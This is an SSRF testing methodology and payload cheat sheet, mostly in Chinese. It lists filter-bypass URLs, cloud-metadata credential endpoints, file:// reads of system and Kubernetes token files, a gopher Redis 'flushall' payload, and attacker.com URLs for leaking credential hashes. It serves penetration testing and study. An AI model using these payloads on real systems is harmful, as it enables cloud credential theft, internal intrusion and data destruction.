---
title: "SSRF Discovery, Cloud Metadata & Filter Bypass"
domain: web
tags: [ssrf, server-side-request-forgery, metadata, imds, aws, gcp, azure, gopher, k8s, cloud, 服务端请求伪造, 云元数据, 内网探测]
summary: "End-to-end SSRF testing: entry discovery, blind confirmation, IP/URL filter bypasses, cloud metadata, and internal protocol pivoting."
---

# SSRF 攻击方法论
> 融合来源：wgpsec/AboutSecurity（方法论主体 + IP 绕过/Gopher/云 SSRF 深度）+ yaklang/hack-skills（攻击手册，见文末附录）。重复段已去重。
> 配套：（WebLogic/Redis RCE 链/DNS Rebinding/K8s CVE）、（各语言 URL 解析差异表 + 全云元数据目录）。
> 本文件自包含：IP 过滤绕过大全（REF: ssrf-bypass）、云 SSRF 进阶（REF: cloud-ssrf）、Gopher payload 全集（REF: gopherus-payloads）全部内联。

---

## Phase 1: 发现 SSRF 入口

**参数名线索**（高度可疑）：
`url`, `uri`, `path`, `src`, `dest`, `redirect`, `callback`, `next`, `data`, `reference`, `site`, `html`, `imageUrl`, `feed`, `target`, `proxy`, `link`

**功能线索**：URL 预览、PDF/图片生成（wkhtmltopdf, puppeteer）、Webhook、远程图片获取、RSS 导入

## Phase 2: 基础 SSRF 验证

```
url=http://127.0.0.1/
url=http://localhost/
url=http://127.0.0.1:PORT/
```

响应差异判断：内容变化 → 有回显 SSRF | 只有状态码 → 半盲 | 无差异 → 全盲

**陷阱**：应用可能过滤 `127.0.0.1` 但放行变体 → 需要绕过（下文对应 REF 章节）

## Phase 3: 协议利用速查

```
url=file:///etc/passwd       # 文件读取（最高价值）
url=file:///flag.txt
url=gopher://127.0.0.1:6379/ # 攻击内部 Redis（⚠️ PHP curl 可用, Python requests 不可用）
url=dict://127.0.0.1:6379/info
```

## Phase 4: 云元数据速查

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/  # AWS
http://metadata.google.internal/computeMetadata/v1/                 # GCP (需 Header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01     # Azure (需 Header)
```

## Phase 5: 利用决策树

```
SSRF 入口确认
├─ 有回显？ → 直接读内容/探测端口
│  ├─ file:// 可用？ → 读取敏感文件（/etc/passwd, /flag.txt, /app/config.py）
│  ├─ 云环境？ → 查询元数据获取凭据 → 下文对应 REF 章节
│  └─ 内网服务？ → 探测 Redis/ES/MongoDB → gopher 利用
├─ 半盲/全盲？
│  ├─ 端口扫描 → 状态码/响应时间差异
│  └─ 外带 → DNS 外带 / 延时差异
├─ IP 过滤？ → 编码绕过 → 下文对应 REF 章节
└─ 协议限制？ → 检查 HTTP-only vs 全协议
```

## 协议与库限制

不同实现支持的协议不同，不是所有 SSRF 都支持所有协议：

| 库/环境 | file:// | gopher:// | dict:// |
|---------|---------|-----------|---------|
| PHP curl | ✅ | ✅ | ✅ |
| Python requests | ❌ | ❌ | ❌ |
| Python urllib | ✅ | ❌ | ❌ |
| Java URLConnection | ✅ | ❌ | ❌ |
| Node.js fetch | ❌ | ❌ | ❌ |

**IP 短格式绕过**：`127.1`、`127.0.1`（省略 0）

## 注意事项

- **file:// 是最高价值协议**：直接读取服务器文件
- **Gopher 陷阱**：PHP curl 支持 gopher，Python requests 不支持
- **SSRF 和 XXE 经常组合**：XXE 中的 SYSTEM 就是 SSRF
- **PDF 生成器 SSRF**：wkhtmltopdf/puppeteer 生成 PDF 时会加载外部资源，注入 `<iframe src="file:///etc/passwd">` 或 `<img src="http://127.0.0.1/">`

---

## IP 过滤绕过大全

当 `127.0.0.1` 和 `localhost` 被过滤时：

```
# 十进制
http://2130706433/          (127.0.0.1 的十进制)
http://0177.0.0.1/          (八进制)

# 十六进制
http://0x7f000001/
http://0x7f.0x0.0x0.0x1/

# IPv6
http://[::1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/

# 特殊域名
http://spoofed.burpcollaborator.net/   (解析到 127.0.0.1)
http://localtest.me/                    (解析到 127.0.0.1)
http://127.0.0.1.nip.io/

# URL 解析差异
http://127.0.0.1@attacker.com/        (@ 前面是 userinfo)
http://attacker.com#@127.0.0.1/
http://127.0.0.1%00@attacker.com/

# 重定向绕过（最可靠）
http://your-server.com/redirect?url=http://127.0.0.1/
```

## 内部服务探测

```
# 常见内部端口
http://127.0.0.1:80/     (Web)
http://127.0.0.1:8080/   (Tomcat/代理)
http://127.0.0.1:8000/   (Django/开发服务器)
http://127.0.0.1:3000/   (Node.js/Grafana)
http://127.0.0.1:5000/   (Flask)
http://127.0.0.1:6379/   (Redis - 可以 RCE!)
http://127.0.0.1:9200/   (Elasticsearch)
http://127.0.0.1:27017/  (MongoDB)
http://127.0.0.1:11211/  (Memcached)
```

## 云元数据（高价值！）

```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP
http://metadata.google.internal/computeMetadata/v1/
(需要 Header: Metadata-Flavor: Google)

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
(需要 Header: Metadata: true)
```

## 协议利用

```
# 文件读取
url=file:///etc/passwd
url=file:///flag.txt
url=file:///app/app.py

# Gopher（可以攻击 Redis/MySQL/SMTP）
url=gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a...

# Dict（探测内部服务）
url=dict://127.0.0.1:6379/info
```

**陷阱**：
- `file://` 可能被禁但 `FILE://` 或 `File://` 可能放行
- gopher 协议在 PHP curl 中默认可用，在 Python requests 中不可用
- 有些 SSRF 只支持 HTTP/HTTPS，不支持 file/gopher

## SSRF 面发现 — 参数名清单与隐蔽入口

任何包含域名 / IP / URL 的参数都算 SSRF 面：

```
loc=       url=       path=       endpoint=
imageUrl=  dest=      redirect=   uri=
callback=  load=      file=       resource=
link=      src=       data=       ref=
```

不易察觉的 SSRF 向量：

- PDF / 截图生成（URL 转图片）
- Webhook 配置字段
- URL 方式的导入/导出（CSV import、RSS/Atom 订阅）
- OAuth redirect URI（有时触发服务端请求）
- 代理链中的 `X-Forwarded-Host` / `X-Real-IP` 头
- XML `DOCTYPE` 外部实体（`file://`、`http://`）
- GraphQL `@link` directive（federation）
- `Content-Type: text/html` 页面被解析 `<link>` preload 头

## 确认方法论（无回显时）

```text
Step 1: 填 Burp Collaborator / interact.sh 地址 → 收到出站请求 = 确认 SSRF
Step 2: 无回调 → 时间差探测端口开关：
        http://192.168.1.1:22   (开 → 快)
        http://192.168.1.1:9999 (关 → 慢/超时)
Step 3: 探测本机关键服务:
        127.0.0.1:2375 (Docker daemon — 最高危!)  :9200 (ES)  :5984 (CouchDB)
        :6379 (Redis)  :8080/:4840 (内部管理)
```

## 云元数据补充（IMDSv2 / 阿里云 / K8s；AWS v1 / GCP / Azure 见上文）

```text
### AWS IMDSv2（要 token —— 但 SSRF 能不能先拿 token？）
Step 1: PUT http://169.254.169.254/latest/api/token
        Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
Step 2: GET http://169.254.169.254/latest/meta-data/
        Header: X-aws-ec2-metadata-token: TOKEN
→ SSRF 支持自定义头 = IMDSv2 全绕过

### 阿里云
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/

### Kubernetes Service Account
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
http://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

## IP 过滤绕过补充

上文已覆盖十进制/十六进制/八进制/IPv6/特殊域名/URL 解析差异/重定向。补充：

- 内网段清单：`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`fc00::/7`
- `169.254.169.254.nip.io`（DNS rebinding 服务直连 metadata）
- 过滤检查的是**解析后 IP** 时：用自己的域名 A 记录指向内网 IP；或 DNS rebinding（第一次解析合法 IP 过滤通过 → 第二次解析内网 IP）

## URL Scheme 补充

```text
file:///proc/net/arp    ← 内网 ARP 表
file:///proc/net/tcp    ← 打开的网络连接

sftp://attacker.com:11111/   ← 触发 SFTP 连接（凭据哈希外带）
ldap://attacker.com:389/     ← 触发 LDAP bind
ftp://attacker.com/          ← 触发 FTP 连接
```
